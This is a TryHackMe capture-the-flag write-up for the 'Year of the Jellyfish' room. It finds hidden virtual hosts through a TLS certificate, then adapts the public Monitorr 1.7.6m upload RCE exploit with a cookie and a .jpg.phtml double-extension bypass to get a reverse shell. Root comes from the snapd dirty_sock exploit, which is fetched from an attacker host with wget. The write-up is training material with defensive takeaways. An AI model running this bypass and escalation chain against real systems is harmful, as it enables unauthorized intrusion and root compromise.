# Year of the Jellyfish

![93 Year of the Jellyfish](../assets/yearofthejellyfish.jpg)

- **Room:** https://tryhackme.com/room/yearofthejellyfish
- **Difficulty:** Hard
- **Duration:** 120 min
- **Type:** CTF — single vulnerable Linux machine, enumeration-heavy web exploitation and local privilege escalation
- **Official description:** "Some boxes sting..."

## Learning objectives

*Inferred from the room's tasks and services — the room does not publish a separate objectives list.*

- Enumerate all TCP ports, then fingerprint the services behind them.
- Read a TLS certificate's subject alternative names to discover virtual hosts.
- Map vhosts to `/etc/hosts` and triage several web applications to find the exploitable one.
- Identify a known-vulnerable application version with SearchSploit and read public exploit code before running it.
- Debug a failing public exploit: adapt it for a self-signed certificate, add a required cookie, and bypass upload filters.
- Bypass image-upload checks with a GIF header, an alternative PHP extension, and a double extension.
- Catch and stabilise a reverse shell as the web-server user.
- Enumerate outdated packages locally and match one to a known local privilege-escalation exploit.
- Escalate to root via the snapd `dirty_sock` vulnerability (CVE-2019-7304).

## Tools used

OpenVPN, Nmap, browser developer tools, SearchSploit / Exploit-DB, Python (`requests`, `urllib3`), `dos2unix`, Netcat (socat or a Python PTY also work for stabilisation), Python HTTP server / `wget` for file transfer, `apt list --upgradeable`.

## Diagrams

### The attack chain — certificate to root

```mermaid
flowchart LR
    A[Nmap full port scan<br/>21, 22, 80, 443<br/>8000, 8096, 22222] --> B[TLS certificate SANs<br/>monitorr / beta / dev<br/>.robyns-petshop.thm]
    B --> C[Monitorr 1.7.6m<br/>on monitorr vhost]
    C --> D[SearchSploit<br/>unauthenticated RCE<br/>EDB 48980]
    D --> E[Adapt exploit<br/>isHuman cookie<br/>GIF header, .jpg.phtml]
    E --> F[Reverse shell<br/>as www-data]
    F --> G[Flag 1<br/>/var/www/flag1.txt]
    F --> H[apt list --upgradeable<br/>snapd 2.32.5]
    H --> I[dirty_sock<br/>CVE-2019-7304<br/>EDB 46362 v2]
    I --> J[dirty_sock user<br/>sudo -s]
    J --> K[root<br/>/root/root.txt]
```

*Diagram: the certificate leaks the vhosts, the monitorr vhost leaks the version, and an outdated snapd package provides the final step to root. Diagram created for this writeup.*

### Debugging the Monitorr upload filter

```mermaid
flowchart TD
    A[Run EDB 48980 as-is] --> B[You are an exploit]
    B --> C[Add cookie<br/>isHuman=1]
    C --> D[Not an image /<br/>was not uploaded]
    D --> E{Which filters<br/>were added?}
    E --> F[php anywhere in<br/>filename is blocked]
    E --> G[Extension allowlist<br/>splits on first dot]
    F --> H[Use .phtml instead<br/>of .php]
    G --> I[Double extension<br/>she_ll.jpg.phtml]
    H --> J[Upload accepted<br/>GIF89a header passes<br/>getimagesize]
    I --> J
    J --> K[GET the uploaded file<br/>reverse shell fires]
```

*Diagram: each error message revealed the next filter; the fix was a cookie plus a double-barrelled extension. Diagram created for this writeup.*

## Methodology

Replace `<TARGET_IP>` with the deployed machine IP and `<ATTACKER_IP>` with your VPN/tun0 IP. Only scan targets you are authorised to test.

### 1. Enumeration

Start with a full TCP port scan — this box hides services on non-standard ports, so a top-1000 scan is not enough:

```bash
nmap -p- -vv <TARGET_IP> -oG initial-scan
nmap -sV -sC -Pn -p 21,22,80,443,8000,8096,22222 -vv -oN common-script-scan <TARGET_IP>
```

Open ports: 21/tcp FTP, 22/tcp SSH, 80/tcp HTTP, 443/tcp HTTPS, 8000/tcp HTTP-alt, 8096/tcp (Jellyfin), and 22222/tcp (a second SSH service). The SSH banners suggest Ubuntu.

The key find is in the TLS certificate on port 443: it is a multi-domain, self-signed certificate for `robyns-petshop.thm` with three subject alternative names — `monitorr.robyns-petshop.thm`, `beta.robyns-petshop.thm`, and `dev.robyns-petshop.thm`. Add all four names to `/etc/hosts`:

```bash
echo "<TARGET_IP> robyns-petshop.thm monitorr.robyns-petshop.thm beta.robyns-petshop.thm dev.robyns-petshop.thm" | sudo tee -a /etc/hosts
```

Triaging the vhosts: the root domain and `dev` serve the same Robyn's Petshop site, `beta` mirrors the unfinished site on port 8000, and `monitorr` serves Monitorr 1.7.6m, a service-monitoring dashboard. FTP, Jellyfin, and both SSH services are rabbit holes for initial access. The version number on the Monitorr page is the lead:

```bash
searchsploit monitorr 1.7.6m
# Monitorr 1.7.6m - Authorization Bypass
# Monitorr 1.7.6m - Remote Code Execution (Unauthenticated)
```

### 2. Initial access — Monitorr RCE, with filter bypasses

The authorisation-bypass exploit (EDB 48981) posts to `/assets/config/_installation_register.php`, which returns 404 here — that endpoint has been removed. The unauthenticated RCE (EDB 48980) targets `/assets/php/upload.php`, which does exist. It uploads a PHP shell with a `GIF89a` header to pass the `getimagesize()` check, then requests the uploaded file to trigger it.

Neither exploit works out of the box; the site has extra defences. Adapt EDB 48980 step by step:

1. **Self-signed certificate:** convert line endings with `dos2unix 48980.py`, then use a `requests.Session()` with `sess.verify = False` (and suppress `urllib3` insecure-request warnings) for both the POST and the GET.
2. **"You are an exploit."** Running it now returns that message and nothing uploads. The browser session carries a cookie named `isHuman` with value `1`; add it to the upload request: `cookies={"isHuman": "1"}`.
3. **Upload filters:** the next error says the file "is not an image or exceeds the webserver's upload size limit". Trial and error shows two added filters on top of `getimagesize()`: the string `php` anywhere in the filename is rejected, and an extension allowlist splits the filename on the first dot. Both fall to a double extension — rename the payload to `she_ll.jpg.phtml` (`.phtml` still executes as PHP, and the allowlist sees `.jpg` first), and update the trigger URL to `/assets/data/usrimg/she_ll.jpg.phtml`.

Start a listener — port 443 is a safe choice in case egress filtering is in play — then run the adapted exploit:

```bash
nc -lvnp 443
./48980.py https://monitorr.robyns-petshop.thm/ <ATTACKER_IP> 443
```

The shell lands as **`www-data`**. Stabilise it (socat, or `python3 -c 'import pty; pty.spawn("/bin/bash")'`), then read the first flag:

```bash
id
cat /var/www/flag1.txt
```

**Answer — Flag 1: Verify in lab — run `cat /var/www/flag1.txt` in your deployed machine and submit the value shown.**

### 3. Privilege escalation — dirty_sock (CVE-2019-7304)

Standard enumeration scripts do not flag this escalation, so check for outdated packages manually:

```bash
apt list --upgradeable
# snapd/bionic-updates,bionic-security 2.48.3+18.04 amd64 [upgradable from: 2.32.5+18.04]
```

snapd 2.32.5 is vulnerable to `dirty_sock` (CVE-2019-7304), a local privilege escalation in snapd versions before 2.37:

```bash
searchsploit snapd 2.32.5
# snapd < 2.37 (Ubuntu) - 'dirty_sock' Local Privilege Escalation (1)
# snapd < 2.37 (Ubuntu) - 'dirty_sock' Local Privilege Escalation (2)
```

Use version 2 (EDB 46362) — version 1 needs outbound internet access from the target. Serve it from your machine and run it on the target:

```bash
# attacker machine
searchsploit -m 46362
dos2unix 46362.py
sudo python3 -m http.server 80

# target, as www-data
cd /tmp
wget http://<ATTACKER_IP>/46362.py
chmod +x 46362.py
./46362.py
```

The script may print errors but still creates a new account named `dirty_sock` with password `dirty_sock` and sudo privileges. Switch to it and escalate:

```bash
su dirty_sock
sudo -s
id
cat /root/root.txt
```

**Answer — Root Flag: Verify in lab — run `cat /root/root.txt` as root in your deployed machine and submit the value shown.**

## All Questions & Answers

| Task | Question | Answer |
|------|----------|--------|
| 1 | Flag 1 | Verify in lab — `cat /var/www/flag1.txt` as `www-data` |
| 1 | Root Flag | Verify in lab — `cat /root/root.txt` as root |

Note: flag values are not reproduced here — read them from your own deployed machine with the `cat` commands above and submit exactly what is shown. Verification: slug `yearofthejellyfish`, Hard, 120 min, and the description "Some boxes sting..." as verified for this batch; the attack path (Monitorr 1.7.6m on `monitorr.robyns-petshop.thm`, EDB 48980 adapted with the `isHuman=1` cookie and `she_ll.jpg.phtml` double extension, shell as `www-data`, flag at `/var/www/flag1.txt`, then snapd 2.32.5 `dirty_sock` EDB 46362 version 2 to root and `/root/root.txt`) is consistent across the room author's walkthrough and independent writeups. The authorisation-bypass exploit (EDB 48981) does not work here because its endpoint was removed.

## Key takeaways

- **Certificates leak infrastructure.** The TLS SAN list handed over three subdomains that DNS enumeration alone might have missed — always inspect the cert.
- **Full port scans matter on hard boxes.** Services on 8000, 8096, and 22222 were mostly rabbit holes, but you only learn that by enumerating everything and triaging.
- **Public exploits are a starting point, not a button.** EDB 48980 needed a session for the self-signed cert, a cookie, and a filename change before it worked — read the code and debug the errors.
- **Error messages map the filter.** "You are an exploit" pointed at the cookie check; the image error pointed at filename filters. Each failure narrowed the bypass.
- **Upload allowlists must parse extensions correctly.** Splitting on the first dot let `.jpg.phtml` through, and `.phtml` executes as PHP — validate the final extension and store uploads outside the web root.
- **Patch management is privilege escalation defence.** A single outdated package (snapd 2.32.5) turned a `www-data` shell into root via a two-year-old CVE; `apt list --upgradeable` is a privesc check worth running even when automated tools stay quiet.

## Sources

- Official room: https://tryhackme.com/room/yearofthejellyfish
